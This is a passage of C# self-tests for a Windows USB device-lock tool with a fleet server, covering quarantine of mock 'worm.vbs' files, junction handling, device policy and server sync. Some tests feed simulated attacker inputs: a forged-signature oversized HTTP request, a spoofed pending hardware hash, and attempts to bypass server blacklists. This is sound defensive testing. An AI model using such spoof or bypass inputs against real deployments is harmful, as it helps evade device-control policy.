// Tests/SelfTests.RecentReleases.cs - Automated Self-Tests 425-465 (Fleet Scale, Scheduled Messages/Power Cancel, Boot Notify & GPO USB Recovery)
// Strict C# 5 syntax for built-in Windows .NET Framework 4.x csc.exe

#if SELF_TEST
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
using System.Threading.Tasks;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Input;
using System.Windows.Interop;
using System.Windows.Media;
using System.Windows.Media.Imaging;
using System.Windows.Threading;
using Microsoft.Win32;
using Ellipse = System.Windows.Shapes.Ellipse;

namespace Daysproject.USBLock
{
    internal static partial class Program
    {
        private static void RunSelfTests_Part5_RecentReleases(UsbEngine engine, DashboardState st, string tempDir, UsbEngine iso, System.Text.RegularExpressions.Regex rxCb)
        {
            // Test 425 (V21-M2, V21-M3): MergeUsedOtpTokensCsv deduplicates & caps at 24, non-auth SaveSecurityConfig preserves PinFailedStreak/UsedOtpTokens, and RecordCrossProcessRestoredExemption runs deadlock-free
            {
                string merged425 = UsbEngine.MergeUsedOtpTokensCsv("A=1,B=2", "B=2,C=3");
                string dir425 = Path.Combine(tempDir, "t425_auth");
                Directory.CreateDirectory(dir425);
                using (UsbEngine eng425 = new UsbEngine(dir425, true))
                {
                    eng425.SavePinWithRecovery("4250");
                    int ls425, tr425;
                    eng425.VerifyPinAttempt("0000", out ls425, out tr425);
                    string sec425P = Path.Combine(dir425, "config", "security.json");
                    var jss425 = new System.Web.Script.Serialization.JavaScriptSerializer();
                    Dictionary<string, object> d425 = jss425.Deserialize<Dictionary<string, object>>(File.ReadAllText(sec425P));
                    d425["UsedOtpTokens"] = "TAG425-0001=111111";
                    File.WriteAllText(sec425P, jss425.Serialize(d425));
                    // Non-auth SaveSecurityConfig via SetMinimizeToTray MUST preserve both PinFailedStreak>=1 and UsedOtpTokens!
                    eng425.SetMinimizeToTray(true);
                    string usedAfter425 = eng425.GetUsedOtpTokensForTest();
                    string sec425Raw = File.ReadAllText(Path.Combine(dir425, "config", "security.json"));
                    bool keptStreak = sec425Raw.IndexOf("\"PinFailedStreak\":1", StringComparison.OrdinalIgnoreCase) >= 0;
                    // V21-M3: Exercise RecordCrossProcessRestoredExemption -> IsCrossProcessRestoredExempt -> RemoveCrossProcessRestoredExemption
                    string f425 = Path.Combine(dir425, "restored.vbs");
                    File.WriteAllText(f425, "WScript.Echo 425");
                    System.Reflection.MethodInfo mRec = typeof(UsbEngine).GetMethod("RecordCrossProcessRestoredExemption", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
                    System.Reflection.MethodInfo mChk = typeof(UsbEngine).GetMethod("IsCrossProcessRestoredExempt", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
                    System.Reflection.MethodInfo mRem = typeof(UsbEngine).GetMethod("RemoveCrossProcessRestoredExemption", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
                    System.Reflection.MethodInfo mSha = typeof(UsbEngine).GetMethod("ComputeSmallFileSha256Hex", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.NonPublic);
                    string sha425 = (string)mSha.Invoke(null, new object[] { f425 });
                    string canon425 = NativeWin32.NormalizeCanonicalPath(f425);
                    mRec.Invoke(eng425, new object[] { canon425, sha425 });
                    bool isEx425 = (bool)mChk.Invoke(eng425, new object[] { canon425, f425 });
                    mRem.Invoke(eng425, new object[] { canon425 });
                    bool isExAfter425 = (bool)mChk.Invoke(eng425, new object[] { canon425, f425 });
                    if (merged425 != "A=1,B=2,C=3" || !keptStreak || usedAfter425.IndexOf("TAG425-0001=111111", StringComparison.Ordinal) < 0 || !isEx425 || isExAfter425)
                    {
                        Console.Error.WriteLine("T425 failed: UsedOtpTokens/PinFailedStreak preservation or restored-allow lock order check failed");
                        Environment.Exit(425);
                    }
                }
            }

            // Test 426 (V21-M4): TryRemoveHostileJunctionByHandle removes real NTFS junction without harming target and refuses real non-junction directories
            {
                string dir426 = Path.Combine(tempDir, "t426_junc");
                string tgt426 = Path.Combine(dir426, "real_target");
                string junc426 = Path.Combine(dir426, "evil_junction");
                string keep426 = Path.Combine(tgt426, "keep.txt");
                Directory.CreateDirectory(tgt426);
                File.WriteAllText(keep426, "SAFE_TARGET_426");
                System.Diagnostics.ProcessStartInfo psi426 = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c mklink /J \"" + junc426 + "\" \"" + tgt426 + "\"");
                psi426.CreateNoWindow = true; psi426.UseShellExecute = false;
                using (System.Diagnostics.Process pr426 = System.Diagnostics.Process.Start(psi426)) { pr426.WaitForExit(4000); }
                bool remJunc = Directory.Exists(junc426) ? NativeWin32.TryRemoveHostileJunctionByHandle(junc426) : true;
                bool remReal = NativeWin32.TryRemoveHostileJunctionByHandle(tgt426);
                if (!remJunc || Directory.Exists(junc426) || remReal || !Directory.Exists(tgt426) || !File.Exists(keep426))
                {
                    Console.Error.WriteLine("T426 failed: TryRemoveHostileJunctionByHandle junction/real-dir safety check failed");
                    Environment.Exit(426);
                }
            }

            // Test 427 (V21-M7): UsbFileAuditor prunes stale _cancelledScanRoots on surprise unplug in SyncMountedUsbDrives
            {
                string dir427 = Path.Combine(tempDir, "t427_aud");
                Directory.CreateDirectory(dir427);
                using (UsbEngine eng427 = new UsbEngine(dir427, true))
                using (UsbFileAuditor aud427 = new UsbFileAuditor(eng427, false, null))
                {
                    aud427.SeedReleaseCooldownTestState(@"Q:\", 0x42700001U, @"Q:\evil.vbs");
                    aud427.ReleaseAllWatchers(true);
                    bool canBefore427; int defB427; uint vsB427;
                    aud427.InspectReleaseCooldownTestState(@"Q:\", out canBefore427, out defB427, out vsB427);
                    aud427.SyncMountedUsbDrives();
                    bool canAfter427; int defA427; uint vsA427;
                    aud427.InspectReleaseCooldownTestState(@"Q:\", out canAfter427, out defA427, out vsA427);
                    if (!canBefore427 || canAfter427)
                    {
                        Console.Error.WriteLine("T427 failed: stale _cancelledScanRoots not pruned after surprise unplug (before=" + canBefore427 + ", after=" + canAfter427 + ")");
                        Environment.Exit(427);
                    }
                }
            }

            // Test 428 (V21-M8): ScanAndCleanUsbRoot scans $RECYCLE.BIN on USB, ToExtendedWin32PathIfTrailingDotOrSpace preserves trailing dot, and ADS :Zone.Identifier quarantines cleanly
            {
                string extDot = NativeWin32.ToExtendedWin32PathIfTrailingDotOrSpace(@"E:\evil.vbs.");
                string extNorm = NativeWin32.ToExtendedWin32PathIfTrailingDotOrSpace(@"E:\normal.txt");
                string dir428 = Path.Combine(tempDir, "t428_mal");
                string usb428 = Path.Combine(dir428, "usbroot");
                string recBin428 = Path.Combine(usb428, "$RECYCLE.BIN");
                Directory.CreateDirectory(recBin428);
                string recEvil = Path.Combine(recBin428, "worm.vbs");
                File.WriteAllText(recEvil, "WScript.Echo 428");
                string adsBase = Path.Combine(usb428, "drop428.vbs");
                File.WriteAllText(adsBase, "WScript.Echo 4282");
                using (UsbEngine eng428 = new UsbEngine(dir428, true))
                {
                    bool adsQuar = eng428.InspectAndQuarantineUsbFile(adsBase + ":Zone.Identifier", "USB428");
                    int recCnt = eng428.ScanAndCleanUsbRoot(usb428, "USB428", true);
                    if (extDot != @"\\?\E:\evil.vbs." || extNorm != @"E:\normal.txt" || !adsQuar || File.Exists(adsBase) || recCnt != 1 || File.Exists(recEvil))
                    {
                        Console.Error.WriteLine("T428 failed: $RECYCLE.BIN scan / trailing-dot extended path / ADS quarantine mismatch (ads=" + adsQuar + ", recCnt=" + recCnt + ")");
                        Environment.Exit(428);
                    }
                }
            }

            // Test 429 (V21-M9, V21-M10, V21-M11): ShouldReEnable blocks USB CDROM/Volume/SD\ in Locked, HasPresentWhitelistedStorageForReadOnly stops at USB hub, ExtractUsbSerialToken handles SD\, composite usbccgp skips double-cycle
            {
                Dictionary<string, PnpNode> g429 = new Dictionary<string, PnpNode>(StringComparer.OrdinalIgnoreCase);
                PnpNode hub429 = new PnpNode { InstanceId = @"USB\VID_05E3&PID_0608\HUBSER429", ClassName = "USB", Service = "USBHUB3", Present = true, IsStarted = true };
                PnpNode usbParent429 = new PnpNode { InstanceId = @"USB\VID_0781&PID_5581\STICK429", ClassName = "USB", Service = "USBSTOR", ParentId = hub429.InstanceId, Present = true, IsStarted = true };
                PnpNode usbCd429 = new PnpNode { InstanceId = @"USBSTOR\CDROM&VEN_SANDISK\STICK429&0", ClassName = "CDROM", ParentId = usbParent429.InstanceId, HasProblem = true, ProblemCode = NativeWin32.CM_PROB_DISABLED };
                PnpNode sdNode429 = new PnpNode { InstanceId = @"SD\VID_03&OID_5344\SDCARD4299&0", ClassName = "DiskDrive", HasProblem = true, ProblemCode = NativeWin32.CM_PROB_DISABLED };
                PnpNode compRoot429 = new PnpNode { InstanceId = @"USB\VID_0999&PID_1234\COMP429", ClassName = "USB", Service = "usbccgp", Present = true, IsStarted = true };
                PnpNode compMi429 = new PnpNode { InstanceId = @"USB\VID_0999&PID_1234&MI_01\7&1234&0&0001", ClassName = "USB", Service = "USBSTOR", ParentId = compRoot429.InstanceId, Present = true, IsStarted = true };
                g429[hub429.InstanceId] = hub429;
                g429[usbParent429.InstanceId] = usbParent429;
                g429[usbCd429.InstanceId] = usbCd429;
                g429[sdNode429.InstanceId] = sdNode429;
                hub429.ChildrenIds.Add(usbParent429.InstanceId);
                usbParent429.ChildrenIds.Add(usbCd429.InstanceId);
                compRoot429.ChildrenIds.Add(compMi429.InstanceId);
                g429[compRoot429.InstanceId] = compRoot429;
                g429[compMi429.InstanceId] = compMi429;

                Dictionary<string, object> lockCfg429 = new Dictionary<string, object> { { "IntendedStorage", "Locked" }, { "IntendedCdRom", "Open" } };
                bool allowUsbCd = UsbEngine.ShouldReEnableUsbNodeUnderPolicy(usbCd429, g429, lockCfg429, new List<Dictionary<string, object>>(), new List<Dictionary<string, object>>(), new HashSet<string>(), false);
                bool allowSd = UsbEngine.ShouldReEnableUsbNodeUnderPolicy(sdNode429, g429, lockCfg429, new List<Dictionary<string, object>>(), new List<Dictionary<string, object>>(), new HashSet<string>(), false);
                string sdSer429 = UsbEngine.ExtractUsbSerialToken(sdNode429.InstanceId);
                bool skipComp429 = UsbEngine.ShouldSkipCompositeUsbParentCycle(compRoot429, g429);

                // Hub-boundary check: whitelisted hub serial HUBSER429 MUST NOT grant ReadOnly write-exemption to unauthorized child disk STICK429!
                string dir429 = Path.Combine(tempDir, "t429_hubbound");
                Directory.CreateDirectory(dir429);
                using (UsbEngine eng429 = new UsbEngine(dir429, true))
                {
                    List<Dictionary<string, object>> hubWl429 = new List<Dictionary<string, object>>
                    {
                        new Dictionary<string, object> { { "HardwareId", @"USB\VID_05E3&PID_0608" }, { "InstanceId", hub429.InstanceId }, { "SerialNumber", "HUBSER429" }, { "MatchScope", "Serial" }, { "IsStorage", true } }
                    };
                    System.Reflection.MethodInfo mHasPres429 = typeof(UsbEngine).GetMethod("HasPresentWhitelistedStorageForReadOnly", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
                    bool hubLeakedRo = (bool)mHasPres429.Invoke(eng429, new object[] { hubWl429, new Dictionary<string, object>(), new List<Dictionary<string, object>>(), g429 });
                    if (allowUsbCd || allowSd || sdSer429 != "SDCARD4299" || !skipComp429 || hubLeakedRo)
                    {
                        Console.Error.WriteLine("T429 failed: storage CDROM/SD / SD serial / usbccgp / hub boundary check mismatch (cd=" + allowUsbCd + ", sd=" + allowSd + ", sdSer=" + sdSer429 + ", skipComp=" + skipComp429 + ", hubLeak=" + hubLeakedRo + ")");
                        Environment.Exit(429);
                    }
                }
            }

            // Test 430 (V21-L1, V21-L2, V21-L5): FleetHub HTTP 413 on oversize body, legacy reconnect clears PendingHardwareHash, ParseCliArgs /? & Status -Pin & Safe Lock, and cellular tether drivers in ManagedServices
            {
                // (a) ParseCliArgs checks
                string ca430, cm430, cp430, cpass430, cf430, cs430, cerr430;
                bool cg430, cu430, csil430, cport430, ctray430, cst430, chelp430;
                int rActHelp = Program.ParseCliArgs(new string[] { "-Action", "/?" }, out ca430, out cm430, out cp430, out cpass430, out cf430, out cs430, out cg430, out cu430, out csil430, out cport430, out ctray430, out cst430, out chelp430, out cerr430);
                int rActExp = Program.ParseCliArgs(new string[] { "-Action", "ExportConfig" }, out ca430, out cm430, out cp430, out cpass430, out cf430, out cs430, out cg430, out cu430, out csil430, out cport430, out ctray430, out cst430, out chelp430, out cerr430);
                int rStatPin = Program.ParseCliArgs(new string[] { "Status", "-Pin", "1234" }, out ca430, out cm430, out cp430, out cpass430, out cf430, out cs430, out cg430, out cu430, out csil430, out cport430, out ctray430, out cst430, out chelp430, out cerr430);
                int rSafeLock = Program.ParseCliArgs(new string[] { "Safe", "Lock" }, out ca430, out cm430, out cp430, out cpass430, out cf430, out cs430, out cg430, out cu430, out csil430, out cport430, out ctray430, out cst430, out chelp430, out cerr430);
                bool safeLockOk = (rSafeLock == 0 && ca430 == "Lock" && cm430 == "Safe");

                // (b) ManagedServices includes qcusbnet/qcwwan/ew_jucdcncm/zteusbnet
                System.Reflection.FieldInfo fMs430 = typeof(UsbEngine).GetField("ManagedServices", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.NonPublic);
                string[] ms430 = fMs430 != null ? (string[])fMs430.GetValue(null) : new string[0];
                bool hasCellSvcs = Array.Exists(ms430, delegate(string x) { return x == "qcusbnet"; }) &&
                                   Array.Exists(ms430, delegate(string x) { return x == "qcwwan"; }) &&
                                   Array.Exists(ms430, delegate(string x) { return x == "ew_jucdcncm"; }) &&
                                   Array.Exists(ms430, delegate(string x) { return x == "zteusbnet"; });

                // (c) FleetHub HTTP 413 Payload Too Large & legacy unpinned node reconnect clears PendingHardwareHash
                string dir430 = Path.Combine(tempDir, "t430_hub");
                Directory.CreateDirectory(dir430);
                string reg430 = Path.Combine(dir430, "reg430.json");
                using (FleetHubServer hub430 = new FleetHubServer(reg430, 0, "KEY430_SECRET_1234", true, null, null, null))
                {
                    hub430.AllowLegacyV1 = true;
                    string err430;
                    if (!hub430.Start(out err430)) Environment.Exit(430);
                    try
                    {
                        string resp413 = "";
                        using (System.Net.Sockets.TcpClient tc = new System.Net.Sockets.TcpClient("127.0.0.1", hub430.BoundPort))
                        {
                            tc.ReceiveTimeout = 2500; tc.SendTimeout = 2500;
                            using (System.Net.Sockets.NetworkStream ns = tc.GetStream())
                            {
                                string raw = "POST /api/fleet/heartbeat HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 500000\r\nX-USBLock-SigVer: 2\r\nX-USBLock-Ts: " + FleetCrypto.NowUnix() + "\r\nX-USBLock-Nonce: n430\r\nX-USBLock-DevId: ND432A\r\nX-USBLock-Sig: " + new string('a', 64) + "\r\n\r\n";
                                byte[] b = System.Text.Encoding.ASCII.GetBytes(raw);
                                ns.Write(b, 0, b.Length); ns.Flush();
                                byte[] rb = new byte[256];
                                int n = ns.Read(rb, 0, rb.Length);
                                resp413 = n > 0 ? System.Text.Encoding.ASCII.GetString(rb, 0, n) : "";
                            }
                        }
                        // Seed unpinned legacy v3.9.0 Approved node with stale PendingHardwareHash, then reconnect cleanly from 127.0.0.1 -> clears PendingHardwareHash!
                        System.Reflection.FieldInfo fNodes430 = typeof(FleetHubServer).GetField("_nodes", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
                        Dictionary<string, FleetNodeRecord> nMap430 = (Dictionary<string, FleetNodeRecord>)fNodes430.GetValue(hub430);
                        nMap430["LG432A"] = new FleetNodeRecord
                        {
                            DeviceId = "LG432A",
                            MachineName = "LEGACY-430",
                            Version = "v3.9.0",
                            IpAddress = "127.0.0.1",
                            Status = "Approved",
                            HardwareHash = "",
                            PendingHardwareHash = "SPOOF_PENDING_430",
                            ApprovalNonce = "NONCE4"
                        };
                        string u430 = "http://127.0.0.1:" + hub430.BoundPort;
                        string prevLhh430 = FleetAgentClient.LocalHardwareHash;
                        try
                        {
                            FleetAgentClient.LocalHardwareHash = "";
                            string s430, g430, a430, p430, e430; List<FleetCommandItem> c430;
                            FleetAgentClient.SendHeartbeat(u430, "KEY430_SECRET_1234", new Dictionary<string, object> { { "deviceId", "LG432A" }, { "hwHash", "" }, { "machineName", "LEGACY-430" }, { "version", "v3.9.0" } }, out s430, out g430, out a430, out p430, out c430, out e430);
                        }
                        finally { FleetAgentClient.LocalHardwareHash = prevLhh430; }
                        bool legCleared = string.IsNullOrEmpty(nMap430["LG432A"].PendingHardwareHash) && string.IsNullOrEmpty(nMap430["LG432A"].ApprovalNonce);
                        if (rActHelp == 0 || rActExp == 0 || rStatPin == 0 || !safeLockOk || !hasCellSvcs ||
                            resp413.IndexOf("413 Payload Too Large", StringComparison.Ordinal) < 0 || !legCleared)
                        {
                            Console.Error.WriteLine("T430 failed: CLI / ManagedServices / HTTP 413 / legacy PendingHardwareHash clear mismatch (413=" + resp413.Split('\r')[0] + ", legClr=" + legCleared + ")");
                            Environment.Exit(430);
                        }
                    }
                    finally { hub430.Stop(); }
                }
            }

            // Test 431 (Client Local WL/BL - A2): Agent TANPA PIN Server tetap read-only (semua mutasi lokal WL/BL wajib gagal)
            {
                string dir431 = Path.Combine(tempDir, "cli431_nopin");
                Directory.CreateDirectory(dir431);
                using (UsbEngine cli431 = new UsbEngine(dir431, true))
                {
                    string key431 = FleetCrypto.GenerateSecretKey();
                    cli431.SaveFleetAndNotifyConfig("Agent", "CLI-431", "LAB", 47821, "http://127.0.0.1:47821", key431, true, false, false, false, true, "", "", "", "", false);
                    if (!cli431.IsAgentWithoutPin()) Environment.Exit(431);

                    bool wlAddBlocked = false, wlRemBlocked = false, blAddBlocked = false, blRemBlocked = false;
                    try { cli431.AddWhitelistFromMetadataForTest("LocalUSB431", @"USB\VID_0781&PID_5581", "SN431A", @"USB\VID_0781&PID_5581\SN431A", "Serial", 0, true); }
                    catch (InvalidOperationException) { wlAddBlocked = true; }
                    try { cli431.RemoveWhitelist(@"USB\VID_0781&PID_5581\SN431A"); }
                    catch (InvalidOperationException) { wlRemBlocked = true; }
                    try { cli431.AddBlacklistFromMetadata("BadUSB431", @"USB\VID_090C&PID_1000", "SN431B", @"USB\VID_090C&PID_1000\SN431B", "Serial", "Test431"); }
                    catch (InvalidOperationException) { blAddBlocked = true; }
                    try { cli431.RemoveBlacklist(@"USB\VID_090C&PID_1000\SN431B"); }
                    catch (InvalidOperationException) { blRemBlocked = true; }

                    if (!wlAddBlocked || !wlRemBlocked || !blAddBlocked || !blRemBlocked)
                    {
                        Console.Error.WriteLine(string.Format("T431 failed: Agent without Server PIN allowed local WL/BL mutation (wlAdd={0} wlRem={1} blAdd={2} blRem={3})", wlAddBlocked, wlRemBlocked, blAddBlocked, blRemBlocked));
                        Environment.Exit(431);
                    }
                }
            }

            // Test 432 (Client Local WL/BL - A1+A2+Sync Merge+Server BL Precedence+Server Read-Only):
            {
                string dir432 = Path.Combine(tempDir, "cli432_pin");
                Directory.CreateDirectory(dir432);
                using (UsbEngine cli432 = new UsbEngine(dir432, true))
                {
                    string key432 = FleetCrypto.GenerateSecretKey();
                    cli432.SaveFleetAndNotifyConfig("Agent", "CLI-432", "LAB", 47821, "http://127.0.0.1:47821", key432, true, false, false, false, true, "", "", "", "", false);

                    System.Web.Script.Serialization.JavaScriptSerializer js432 = new System.Web.Script.Serialization.JavaScriptSerializer();
                    Dictionary<string, object> sec432 = new Dictionary<string, object>();
                    sec432["PinEnabled"] = true;
                    sec432["PinHash"] = "AABBCCDD00112233445566778899AABB";
                    sec432["PinSalt"] = "SALT432";
                    sec432["ClientDefaultMode"] = "Safe";

                    List<Dictionary<string, object>> srvWl1 = new List<Dictionary<string, object>>();
                    srvWl1.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "ServerWL1" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                        { "HardwareId", @"USB\VID_0781&PID_5581" }, { "InstanceId", @"USB\VID_0781&PID_5581\SRVWL1" },
                        { "SerialNumber", "SRVWL1" }, { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:00" }
                    });
                    List<Dictionary<string, object>> srvBl1 = new List<Dictionary<string, object>>();
                    srvBl1.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "ServerBL1" }, { "HardwareId", @"USB\VID_090C&PID_1000" },
                        { "InstanceId", @"USB\VID_090C&PID_1000\SRVBL1" }, { "SerialNumber", "SRVBL1" },
                        { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:00" }, { "Reason", "Server Ban 1" }
                    });

                    Dictionary<string, object> b1 = new Dictionary<string, object>();
                    b1["Format"] = "DaysprojectUSBLockHubPolicy_v1";
                    b1["Security"] = sec432;
                    b1["Whitelist"] = srvWl1;
                    b1["Blacklist"] = srvBl1;
                    string plain1 = js432.Serialize(b1);
                    string hash1 = FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(plain1)).Substring(0, 16).ToUpperInvariant();
                    string enc1 = FleetCrypto.EncryptHubPolicyPayload(key432, plain1);
                    bool app1;
                    if (!cli432.ApplyHubSharedPolicyPayload(key432, hash1, enc1, out app1) || !app1) Environment.Exit(432);

                    DashboardState st432a = cli432.GetDashboardData();
                    if (!st432a.PinEnabled || !st432a.HasPinHash || cli432.IsAgentWithoutPin() ||
                        st432a.Whitelist.Count != 1 || !st432a.Whitelist[0].IsFromServer ||
                        st432a.Blacklist.Count != 1 || !st432a.Blacklist[0].IsFromServer)
                    {
                        Console.Error.WriteLine("T432.a failed: initial Server sync badges/PIN mismatch");
                        Environment.Exit(432);
                    }

                    // Agent adds local WL & local BL
                    if (!cli432.AddWhitelistFromMetadataForTest("LocalWL1", @"USB\VID_0781&PID_5581", "LOCWL1", @"USB\VID_0781&PID_5581\LOCWL1", "Serial", 0, true)) Environment.Exit(432);
                    if (!cli432.AddWhitelistFromMetadataForTest("LocalWL2_ToPrune", @"USB\VID_13FE&PID_6300", "LOCWL2", @"USB\VID_13FE&PID_6300\LOCWL2", "Serial", 0, true)) Environment.Exit(432);
                    if (!cli432.AddBlacklistFromMetadata("LocalBL1", @"USB\VID_0951&PID_1666", "LOCBL1", @"USB\VID_0951&PID_1666\LOCBL1", "Serial", "Local Ban 1")) Environment.Exit(432);

                    // Cannot locally whitelist a Server-Blacklisted device
                    bool srvBlBlockedLocalWl = false;
                    try { cli432.AddWhitelistFromMetadataForTest("TryBypassSrvBL", @"USB\VID_090C&PID_1000", "SRVBL1", @"USB\VID_090C&PID_1000\SRVBL1", "Serial", 0, true); }
                    catch (InvalidOperationException) { srvBlBlockedLocalWl = true; }

                    // Cannot remove Server WL or Server BL from Agent
                    bool srvWlRemBlocked = false, srvBlRemBlocked = false;
                    try { cli432.RemoveWhitelist(@"USB\VID_0781&PID_5581\SRVWL1"); }
                    catch (InvalidOperationException) { srvWlRemBlocked = true; }
                    try { cli432.RemoveBlacklist(@"USB\VID_090C&PID_1000\SRVBL1"); }
                    catch (InvalidOperationException) { srvBlRemBlocked = true; }

                    if (!srvBlBlockedLocalWl || !srvWlRemBlocked || !srvBlRemBlocked)
                    {
                        Console.Error.WriteLine(string.Format("T432.b failed: Server precedence/readonly broken ({0},{1},{2})", srvBlBlockedLocalWl, srvWlRemBlocked, srvBlRemBlocked));
                        Environment.Exit(432);
                    }

                    // Sync Bundle 2: Server adds SRVWL2 and bans LOCWL2 via SRVBL2 -> LOCWL1 & LOCBL1 survive, LOCWL2 pruned!
                    List<Dictionary<string, object>> srvWl2 = new List<Dictionary<string, object>>(srvWl1);
                    srvWl2.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "ServerWL2" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                        { "HardwareId", @"USB\VID_0781&PID_5581" }, { "InstanceId", @"USB\VID_0781&PID_5581\SRVWL2" },
                        { "SerialNumber", "SRVWL2" }, { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:05" }
                    });
                    List<Dictionary<string, object>> srvBl2 = new List<Dictionary<string, object>>(srvBl1);
                    srvBl2.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "ServerBL2_KillsLocalWL2" }, { "HardwareId", @"USB\VID_13FE&PID_6300" },
                        { "InstanceId", @"USB\VID_13FE&PID_6300\LOCWL2" }, { "SerialNumber", "LOCWL2" },
                        { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:05" }, { "Reason", "Server Ban 2" }
                    });
                    Dictionary<string, object> b2 = new Dictionary<string, object>();
                    b2["Format"] = "DaysprojectUSBLockHubPolicy_v1";
                    b2["Security"] = sec432;
                    b2["Whitelist"] = srvWl2;
                    b2["Blacklist"] = srvBl2;
                    string plain2 = js432.Serialize(b2);
                    string hash2 = FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(plain2)).Substring(0, 16).ToUpperInvariant();
                    string enc2 = FleetCrypto.EncryptHubPolicyPayload(key432, plain2);
                    bool app2;
                    if (!cli432.ApplyHubSharedPolicyPayload(key432, hash2, enc2, out app2) || !app2) Environment.Exit(432);

                    DashboardState st432b = cli432.GetDashboardData();
                    bool hasSrvWl1 = false, hasSrvWl2 = false, hasLocWl1 = false, hasLocWl2 = false;
                    for (int i = 0; i < st432b.Whitelist.Count; i++)
                    {
                        WhitelistItem w = st432b.Whitelist[i];
                        if (w.SerialNumber == "SRVWL1" && w.IsFromServer) hasSrvWl1 = true;
                        if (w.SerialNumber == "SRVWL2" && w.IsFromServer) hasSrvWl2 = true;
                        if (w.SerialNumber == "LOCWL1" && !w.IsFromServer) hasLocWl1 = true;
                        if (w.SerialNumber == "LOCWL2") hasLocWl2 = true;
                    }
                    bool hasSrvBl1 = false, hasSrvBl2 = false, hasLocBl1 = false;
                    for (int i = 0; i < st432b.Blacklist.Count; i++)
                    {
                        BlacklistItem bl = st432b.Blacklist[i];
                        if (bl.SerialNumber == "SRVBL1" && bl.IsFromServer) hasSrvBl1 = true;
                        if (bl.SerialNumber == "LOCWL2" && bl.IsFromServer) hasSrvBl2 = true;
                        if (bl.SerialNumber == "LOCBL1" && !bl.IsFromServer) hasLocBl1 = true;
                    }
                    if (!hasSrvWl1 || !hasSrvWl2 || !hasLocWl1 || hasLocWl2 || !hasSrvBl1 || !hasSrvBl2 || !hasLocBl1)
                    {
                        Console.Error.WriteLine(string.Format("T432.c failed: post-sync merge mismatch (wl={0},{1},{2},pruned={3}; bl={4},{5},{6})", hasSrvWl1, hasSrvWl2, hasLocWl1, !hasLocWl2, hasSrvBl1, hasSrvBl2, hasLocBl1));
                        Environment.Exit(432);
                    }

                    // Removing local entries succeeds while Server entries stay untouched
                    if (!cli432.RemoveWhitelist(@"USB\VID_0781&PID_5581\LOCWL1") || !cli432.RemoveBlacklist(@"USB\VID_0951&PID_1666\LOCBL1"))
                    {
                        Console.Error.WriteLine("T432.d failed: removing local WL/BL on Agent failed");
                        Environment.Exit(432);
                    }
                    DashboardState st432c = cli432.GetDashboardData();
                    if (st432c.Whitelist.Count != 2 || st432c.Blacklist.Count != 2)
                    {
                        Console.Error.WriteLine(string.Format("T432.e failed: expected 2 Server WL and 2 Server BL after local delete, got {0}/{1}", st432c.Whitelist.Count, st432c.Blacklist.Count));
                        Environment.Exit(432);
                    }
                }
            }

            // Test 433 (Server WL preserved under Local BL + Server MasterKey protected + Legacy entry default-to-Server):
            {
                string dir433 = Path.Combine(tempDir, "cli433_edge");
                Directory.CreateDirectory(dir433);
                using (UsbEngine cli433 = new UsbEngine(dir433, true))
                {
                    string key433 = FleetCrypto.GenerateSecretKey();
                    cli433.SaveFleetAndNotifyConfig("Agent", "CLI-433", "LAB", 47821, "http://127.0.0.1:47821", key433, true, false, false, false, true, "", "", "", "", false);

                    System.Web.Script.Serialization.JavaScriptSerializer js433 = new System.Web.Script.Serialization.JavaScriptSerializer();
                    Dictionary<string, object> sec433 = new Dictionary<string, object>();
                    sec433["PinEnabled"] = true;
                    sec433["PinHash"] = "AABBCCDD00112233445566778899AACC";
                    sec433["PinSalt"] = "SALT433";
                    sec433["ClientDefaultMode"] = "Safe";
                    sec433["MasterKeyEnabled"] = true;
                    sec433["MasterKeyName"] = "AdminKey433";
                    sec433["MasterKeyHardwareId"] = @"USB\VID_ABCD&PID_1234";
                    sec433["MasterKeySerial"] = "MK433SER";
                    sec433["MasterKeyInstanceId"] = @"USB\VID_ABCD&PID_1234\MK433SER";

                    List<Dictionary<string, object>> srvWl433 = new List<Dictionary<string, object>>();
                    srvWl433.Add(new Dictionary<string, object>
                    {
                        { "FriendlyName", "ServerWL_Protected" }, { "Class", "DiskDrive" }, { "IsStorage", true },
                        { "HardwareId", @"USB\VID_0781&PID_5599" }, { "InstanceId", @"USB\VID_0781&PID_5599\SN433P" },
                        { "SerialNumber", "SN433P" }, { "MatchScope", "Serial" }, { "AddedAt", "2026-12-02 10:10" }
                    });

                    Dictionary<string, object> b433 = new Dictionary<string, object>();
                    b433["Format"] = "DaysprojectUSBLockHubPolicy_v1";
                    b433["Security"] = sec433;
                    b433["Whitelist"] = srvWl433;
                    b433["Blacklist"] = new List<Dictionary<string, object>>();
                    string plain433 = js433.Serialize(b433);
                    string hash433 = FleetCrypto.ComputeSha256Hex(System.Text.Encoding.UTF8.GetBytes(plain433)).Substring(0, 16).ToUpperInvariant();
                    string enc433 = FleetCrypto.EncryptHubPolicyPayload(key433, plain433);
                    bool app433;
                    if (!cli433.ApplyHubSharedPolicyPayload(key433, hash433, enc433, out app433) || !app433) Environment.Exit(433);

                    // A: Local BL cannot block Server Master Key
                    bool mkBlocked = false;
                    try { cli433.AddBlacklistFromMetadata("TryBanMK", @"USB\VID_ABCD&PID_1234", "MK433SER", @"USB\VID_ABCD&PID_1234\MK433SER", "Serial", "BanMK"); }
